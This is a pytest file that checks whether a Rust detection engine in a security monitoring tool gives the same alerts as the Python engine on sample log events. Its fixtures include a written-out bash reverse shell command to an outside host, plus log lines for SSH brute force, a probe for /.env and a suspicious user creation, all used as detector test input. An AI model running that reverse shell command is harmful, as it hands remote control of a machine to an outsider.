"""Parity tests for the optional Rust detection hot path."""
from __future__ import annotations

import os

import pytest

from alderson_fleet.config import Settings
from alderson_fleet.manager import detection
from alderson_fleet.manager.rust_detect import RustDetector
from test_detection_ruleset import NEAR_MISS, POSITIVE

BIN = os.environ.get("ALDFLEET_RUST_DETECT_BIN", "/usr/local/bin/alderson-detect")


@pytest.mark.skipif(not (os.path.isfile(BIN) and os.access(BIN, os.X_OK)), reason="Rust detector binary is not installed")
def test_rust_detector_matches_python_on_representative_events():
    settings = Settings(dsn="", ioc_file="")
    events = [
        {"seq": 1, "ts": None, "source": "journald:sshd", "category": "auth", "surface": "auth",
         "raw": "sshd[12]: Failed password for invalid user admin from 203.0.113.7 port 22 ssh2"},
        {"seq": 2, "ts": None, "source": "journald:usermod", "category": "audit", "surface": "audit",
         "raw": "usermod[12]: add 'bob' to group 'sudo'"},
        {"seq": 3, "ts": None, "source": "journald:audit", "category": "audit", "surface": "audit",
         "raw": "bash -i >& /dev/tcp/198.51.100.5/4444 0>&1"},
        {"seq": 4, "ts": None, "source": "file:/var/log/audit/audit.log", "category": "audit", "surface": "audit",
         "raw": 'type=SYSCALL msg=audit(1800000000.1:42): arch=c000003e syscall=59 success=yes pid=2 ppid=1 '
                'auid=0 uid=0 euid=0 comm="bash" exe="/bin/bash" key="alderson_exec"'},
        {"seq": 5, "ts": None, "source": "nginx:access", "category": "http", "surface": "http",
         "raw": '203.0.113.5 - - [27/Dec/2026:10:00:00 +0700] "GET /.env HTTP/1.1" 404 153 "-" "curl/8"'},
        {"seq": 6, "ts": None, "source": "journald:sudo", "category": "auth", "surface": "auth",
         "raw": "sudo: budi : TTY=pts/0 ; PWD=/home/budi ; USER=root ; COMMAND=/usr/sbin/useradd evil"},
    ]
    # every fixture of the ruleset must give the same alerts in both engines
    events += [{"seq": i, "ts": None, "source": source, "category": category, "surface": category, "raw": raw}
               for i, (_, raw, source, category) in enumerate(POSITIVE + NEAR_MISS, 10)]
    detector = RustDetector(settings)
    try:
        rust = detector.detect("a1", events)
    finally:
        detector.close()
    for event, rust_alerts in zip(events, rust):
        py_alerts = detection.detect_event(settings, "a1", {**event, "agent_id": "a1"})
        strip = lambda alerts: [{k: v for k, v in a.items() if k not in ("ts", "agent_id")} for a in alerts]
        assert strip(rust_alerts) == strip(py_alerts), event["raw"]


@pytest.mark.skipif(not (os.path.isfile(BIN) and os.access(BIN, os.X_OK)), reason="Rust detector binary is not installed")
def test_rust_export_is_json_serializable():
    import json
    from alderson_fleet.manager.detection import export_rules
    bundle = export_rules(Settings(dsn="", ioc_file=""))
    raw = json.dumps(bundle)
    assert "decoders" in bundle and "builtin" in bundle and "wazuh" in bundle
    assert bundle["builtin"] and len(bundle["wazuh"]) >= 100 and len(raw) > 10000
